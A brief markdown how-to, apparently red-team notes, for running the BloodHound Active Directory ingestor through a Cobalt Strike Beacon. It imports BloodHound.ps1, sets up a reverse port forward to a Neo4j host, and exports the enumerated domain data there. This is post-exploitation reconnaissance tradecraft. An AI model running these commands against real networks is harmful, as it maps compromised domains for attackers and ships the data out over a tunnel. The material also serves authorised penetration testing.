# Ingestion using Beacon Reverse Port Forwards

1. Import BloodHound.ps1 using: **powershell-import \<path-to-BloodHound.ps1\>**
2. Set up a reverse port forward in beacon: **rportforward 7474 \<neo4j host/ip\> 7474**
3. Run the ingestor: **powershell Get-BloodHoundData | Export-BloodHoundData -URI http://127.0.0.1:7474 -UserPass "user:pass"**